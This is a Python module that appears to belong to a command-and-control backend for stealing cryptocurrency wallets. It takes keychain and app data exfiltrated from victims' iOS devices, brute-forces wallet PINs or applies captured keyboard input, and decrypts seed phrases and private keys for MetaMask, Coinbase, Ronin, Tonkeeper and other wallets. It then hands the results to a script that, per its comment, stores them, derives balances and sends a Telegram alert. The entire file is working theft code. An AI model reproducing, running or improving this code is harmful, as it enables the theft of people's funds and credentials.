#!/usr/bin/env python3
"""定时任务共用：读 config.php、取 war_password_jobs、调用 wallet_password。"""
import json
import os
import re
import sys
from pathlib import Path

import pymysql

HERE = Path(__file__).resolve().parent
C2_ROOT = HERE.parents[1]
sys.path.insert(0, str(HERE))

import wallet_password as wp  # noqa: E402

# 样例密码不带进定时任务。纯数字靠穷举，长密码只用来自键盘的那条。
for _name in (
    "METAMASK_KNOWN_PASSWORDS",
    "IMTOKEN_KNOWN_PASSWORDS",
    "TRONLINK_KNOWN_PASSWORDS",
    "GLOBAL_WALLET_KNOWN_PASSWORDS",
    "OKX_KNOWN_PASSWORDS",
    "COINBASE_KNOWN_PASSWORDS",
    "RONIN_KNOWN_PASSWORDS",
    "TONKEEPER_KNOWN_PASSWORDS",
    "TONHUB_KNOWN_PASSWORDS",
    "MYTONWALLET_KNOWN_PASSWORDS",
):
    if hasattr(wp, _name):
        setattr(wp, _name, ())

DIGIT = {
    "tonkeeper": 4,
    "tonhub": 4,
    "mytonwallet": 4,
    "ronin": 6,
    "coinbase": 6,
}
PIN_CRON_STOP = ("ronin", "coinbase")
LONG = ("metamask", "imtoken", "tronlink", "token_pocket", "okx")
PIN6 = ("ronin", "coinbase")
BUNDLE_WALLET = {
    "io.metamask.MetaMask": "metamask",
    "im.token.app": "imtoken",
    "com.tronlink.hdwallet": "tronlink",
    "com.global.wallet.ios": "token_pocket",
    "com.okx.wallet": "okx",
    "com.okex.OKExAppstoreFull": "okx",
    "org.toshi.distribution": "coinbase",
    "com.bakkenbaeck.token": "coinbase",
    "com.skymavis.Genesis": "ronin",
}


def read_php_define(text, name):
    m = re.search(r"define\('%s',\s*'([^']*)'\)" % re.escape(name), text)
    if m:
        return m.group(1)
    m = re.search(r"define\('%s',\s*(\d+)\)" % re.escape(name), text)
    return m.group(1) if m else ""


def connect():
    cfg = C2_ROOT / "config.php"
    text = cfg.read_text(encoding="utf-8", errors="replace")
    return pymysql.connect(
        host=read_php_define(text, "ADM_DB_HOST") or "127.0.0.1",
        port=int(read_php_define(text, "ADM_DB_PORT") or "3306"),
        user=read_php_define(text, "ADM_DB_USER"),
        password=read_php_define(text, "ADM_DB_PASS"),
        database=read_php_define(text, "ADM_DB_NAME"),
        charset="utf8mb4",
        autocommit=True,
        cursorclass=pymysql.cursors.DictCursor,
    )


def load_payload(war_path):
    path = Path(war_path)
    payload = path / "payload.bin" if path.is_dir() else path
    if not payload.is_file():
        alt = path / "payload.bin"
        payload = alt if alt.is_file() else payload
    with open(payload, encoding="utf-8") as f:
        data = json.load(f)
    if "keychain" not in data:
        data["keychain"] = {"tables": {}, "wallets": {}}
    return data, payload


def write_crack(payload_path, wallet, body):
    out = Path(payload_path).parent / ("crack_%s.json" % wallet)
    out.write_text(json.dumps(body, ensure_ascii=False, indent=2), encoding="utf-8")
    return out


def _export_entry(entry):
    out = {}
    for key in ("mnemonics", "privateKeys", "zprvs"):
        rows = entry.get(key) if isinstance(entry, dict) else None
        if isinstance(rows, list) and rows:
            out[key] = rows
    return out


def publish_success(job, password, entry, payload_path):
    """与 war 解密成功后一样：入库、推导余额、发 Telegram。"""
    import subprocess

    export_body = _export_entry(entry)
    crack = {
        "status": "done",
        "password": password,
        "result": entry,
    }
    wallet = job.get("wallet") or ""
    write_crack(payload_path, wallet, crack)
    if not export_body:
        print("no mnemonic to ingest", wallet, file=sys.stderr)
        return
    export = {wallet: export_body}
    dec = Path(payload_path).parent / ("decrypted_%s.json" % wallet)
    dec.write_text(json.dumps(export, ensure_ascii=False, indent=2), encoding="utf-8")
    php = os.environ.get("PHP_BIN", "php")
    script = C2_ROOT / "tools" / "php" / "finish_password_crack.php"
    proc = subprocess.run(
        [php, str(script), str(job["device_id"]), str(dec)],
        cwd=str(C2_ROOT),
        capture_output=True,
        text=True,
    )
    if proc.returncode != 0:
        print(proc.stderr or proc.stdout or "finish_password_crack failed", file=sys.stderr)
        return
    marker = Path(payload_path).parent / ("ingested_%s.ok" % wallet)
    marker.write_text("ok\n", encoding="utf-8")
    print(proc.stdout.strip(), file=sys.stderr)


def mark(cur, job_id, status, password=""):
    cur.execute(
        "UPDATE war_password_jobs SET status=%s, password=%s, updated_at=NOW() WHERE id=%s",
        (status, password or "", job_id),
    )


def try_token_pocket(data, password):
    import io
    import os
    import tarfile
    import tempfile

    files = {}
    files.update(wp._sandbox_file_bytes(data, "token_pocket"))
    files.update(wp._sandbox_file_bytes(data, "global_wallet"))
    if not files:
        return False, {"status": "failed", "reason": "no sandbox"}
    fd, path = tempfile.mkstemp(suffix=".tar")
    os.close(fd)
    try:
        with tarfile.open(path, "w") as tf:
            for name, raw in files.items():
                member = name if name.startswith("/") else "app/" + name
                info = tarfile.TarInfo(member)
                info.size = len(raw)
                tf.addfile(info, io.BytesIO(raw))
        phrases, keys = wp._global_wallet_secrets(path, [password])
    finally:
        try:
            os.remove(path)
        except OSError:
            pass
    if phrases or keys:
        return True, {
            "status": "success",
            "mnemonics": [{"mnemonic": p} for p in phrases],
            "privateKeys": [{"privateKey": k} for k in keys],
        }
    return False, {"status": "failed"}


def digit_flag_path(device_id, wallet):
    folder = C2_ROOT / "data" / "digit_flags"
    folder.mkdir(parents=True, exist_ok=True)
    return folder / ("%s_%s.txt" % (int(device_id), wallet))


def read_digit_flag(device_id, wallet):
    path = digit_flag_path(device_id, wallet)
    if not path.is_file():
        return ""
    return path.read_text(encoding="utf-8").strip()


def write_digit_flag(device_id, wallet, value):
    """1 键盘或穷举已解开，定时任务停止。0 这次没解开，定时任务继续。"""
    if wallet not in PIN_CRON_STOP:
        return None
    if str(value) != "1" and read_digit_flag(device_id, wallet) == "1":
        return digit_flag_path(device_id, wallet)
    path = digit_flag_path(device_id, wallet)
    path.write_text("1\n" if str(value) == "1" else "0\n", encoding="utf-8")
    return path


def prepare_digit(data, wallet):
    """材料只取一次。后面每个数字只做这一只钱包的密码运算。"""
    if wallet == "tonkeeper":
        chunk = None
        for item in data["keychain"]["wallets"].get("tonkeeper", {}).get("items", []):
            if item.get("account") == "encrypted_chunk0":
                chunk = wp.kc_json(item)
                break
        if chunk:
            return ("tonkeeper", chunk)
    elif wallet == "tonhub":
        embedded = wp._sandbox_file_bytes(data, "tonhub")
        mmkv = next(iter(embedded.values())) if embedded else None
        if mmkv is None:
            _source, mmkv = wp._load_tonhub_mmkv()
        if mmkv:
            text = mmkv.decode("latin-1", errors="replace")
            salt_m = re.search(r"ton-storage-passcode-naclA@([0-9a-fA-F]{64})", text)
            enc_m = re.search(r"ton-storage-passcode-enc-key-[0-9a-fA-F]{64}a`([A-Za-z0-9+/=]+)", text)
            state_m = re.search(r'\{"version":2,"selected":0,"addresses":\[.*?\]\}', text)
            if salt_m and enc_m and state_m:
                return (
                    "tonhub",
                    salt_m.group(1),
                    __import__("base64").b64decode(enc_m.group(1)),
                    json.loads(state_m.group()),
                )
    elif wallet == "mytonwallet":
        items = wp.items_for_wallet(data, "mytonwallet")
        hw = cred = None
        secrets = []
        for item in items:
            acc = item.get("account") or ""
            if acc == "mtw_enclave_data":
                hw = wp.kc_raw(item)
            elif acc == "auth:passcode_credential":
                cred = wp.kc_json(item)
            elif acc.startswith("secret#"):
                text = wp.kc_utf8(item)
                if text:
                    secrets.append(text.replace("\\/", "/"))
        if hw and cred and secrets:
            try:
                import base64
                salt = base64.b64decode(cred["salt"])
                wrapped = base64.b64decode(cred["wrappedMasterKey"].replace("\\/", "/"))
                kek_enc = wp._mtw_gcm_open(hw, wrapped).decode("utf-8")
                return ("mytonwallet", salt, kek_enc, hw, secrets)
            except Exception:
                return None
    elif wallet == "coinbase":
        items = wp.items_for_wallet(data, "coinbase_wallet")
        blob = None
        for item in items:
            if item.get("account") == "coinbase-wallet" and "Mnemonic" in (item.get("service") or ""):
                blob = wp.kc_raw(item)
                break
        salt = wp._coinbase_pin_salt(data)
        if blob and salt:
            return ("coinbase", blob, salt)
    elif wallet == "ronin":
        items = wp.items_for_wallet(data, "ronin_wallet")
        wallet_pw = None
        seeds = []
        for item in items:
            acc = item.get("account") or ""
            parsed = wp.kc_json(item)
            if not parsed:
                continue
            if acc == "wallet-password" and parsed.get("WALLET_PASSWORD"):
                wallet_pw = json.loads(parsed["WALLET_PASSWORD"])
            if acc == "wallet-account":
                for key, val in parsed.items():
                    if key.startswith("SEED_PHRASE|"):
                        seeds.append(json.loads(val))
        if wallet_pw and seeds:
            return ("ronin", wallet_pw, seeds)
    return None


def _phrases_entry(phrases):
    if not phrases:
        return False, {}
    return True, {"status": "success", "mnemonics": [{"mnemonic": p} for p in phrases]}


def check_prepared(prepared, pin):
    kind = prepared[0]
    if kind == "tonkeeper":
        pt = wp._tonkeeper_open_chunk(prepared[1], pin)
        if not pt:
            return False, {}
        return _phrases_entry(wp._tonkeeper_phrases(pt))
    if kind == "tonhub":
        _kind, salt_hex, enc_key_blob, state = prepared
        try:
            app_key = wp._tonhub_open_box(wp._tonhub_passcode_key(pin, salt_hex), enc_key_blob)
        except Exception:
            return False, {}
        phrases = []
        for item in state.get("addresses") or []:
            secret = item.get("secretKeyEnc")
            if not secret:
                continue
            try:
                pt = wp._tonhub_open_box(app_key, __import__("base64").b64decode(secret))
            except Exception:
                continue
            phrase = " ".join(pt.decode("utf-8", errors="replace").split())
            if wp._looks_like_mnemonic(phrase) and phrase not in phrases:
                phrases.append(phrase)
        return _phrases_entry(phrases)
    if kind == "mytonwallet":
        import base64
        from Crypto.Protocol.KDF import PBKDF2
        from Crypto.Hash import SHA256

        salt, kek_enc, hw, secrets = prepared[1], prepared[2], prepared[3], prepared[4]
        try:
            kek = PBKDF2(pin.encode("utf-8"), salt, 32, count=100000, hmac_hash_module=SHA256)
            master = wp._mtw_gcm_open(kek, base64.b64decode(kek_enc))
        except Exception:
            return False, {}
        phrases = []
        for secret in secrets:
            try:
                inner = wp._mtw_gcm_open(hw, base64.b64decode(secret)).decode("utf-8")
                phrase = " ".join(wp._mtw_gcm_open(master, base64.b64decode(inner)).decode("utf-8").split())
            except Exception:
                continue
            if wp._looks_like_mnemonic(phrase) and phrase not in phrases:
                phrases.append(phrase)
        return _phrases_entry(phrases)
    if kind == "coinbase":
        import hashlib
        from Crypto.Cipher import AES
        from Crypto.Util.Padding import unpad

        blob, salt = prepared[1], prepared[2]
        key = hashlib.pbkdf2_hmac("sha256", pin.encode("utf-8"), salt, 50000, dklen=32)
        try:
            pt = unpad(AES.new(key, AES.MODE_CBC, blob[:16]).decrypt(blob[16:]), 16)
            obj = json.loads(pt.decode("utf-8"))
        except Exception:
            return False, {}
        phrases = []
        values = obj.values() if isinstance(obj, dict) else []
        for val in values:
            if isinstance(val, str) and wp._looks_like_mnemonic(val) and val not in phrases:
                phrases.append(val)
        if not phrases:
            return False, {}
        return True, {"status": "success", "mnemonics": [{"mnemonic": p} for p in phrases]}
    if kind == "ronin":
        wallet_pw, seeds = prepared[1], prepared[2]
        try:
            inner = wp._ronin_cryptojs_decrypt(wallet_pw, pin)
        except Exception:
            return False, {}
        phrases = []
        for blob in seeds:
            try:
                plain = wp._ronin_cryptojs_decrypt(blob, inner)
            except Exception:
                continue
            try:
                seed = json.loads(plain).get("seed")
            except Exception:
                seed = plain
            if seed and wp._looks_like_mnemonic(seed) and seed not in phrases:
                phrases.append(seed)
        if not phrases:
            return False, {}
        return True, {"status": "success", "mnemonics": [{"mnemonic": p} for p in phrases]}
    return False, {}


def try_wallet(data, wallet, password):
    results = {}
    passwords = [password]
    if wallet == "tonkeeper":
        wp.process_tonkeeper(data, results, [], passwords)
        key = "tonkeeper"
    elif wallet == "tonhub":
        wp.process_tonhub(data, results, passwords)
        key = "tonhub"
    elif wallet == "mytonwallet":
        wp.process_mytonwallet(data, results, [], passwords)
        key = "mytonwallet"
    elif wallet == "ronin":
        wp.process_ronin_wallet(data, results, [], passwords)
        key = "ronin_wallet"
    elif wallet == "coinbase":
        wp.process_coinbase_wallet(data, results, [], passwords)
        key = "coinbase_wallet"
    elif wallet == "metamask":
        wp.process_metamask(data, results, [], passwords)
        key = "metamask"
    elif wallet == "imtoken":
        wp.process_imtoken(data, results, [], passwords)
        key = "imtoken"
    elif wallet == "tronlink":
        wp.process_tronlink(data, results, passwords)
        key = "tronlink"
    elif wallet == "okx":
        wp.process_okx(data, results, [], passwords)
        key = "okx"
    elif wallet == "token_pocket":
        try:
            wp.process_global_wallet(data, results, [password])
        except Exception as e:
            return False, {"status": "failed", "reason": str(e)}
        entry = results.get("global_wallet") or {}
        return entry.get("status") == "success", entry
    else:
        return False, {"status": "failed", "reason": "unknown wallet"}
    entry = results.get(key) or {}
    return entry.get("status") == "success", entry
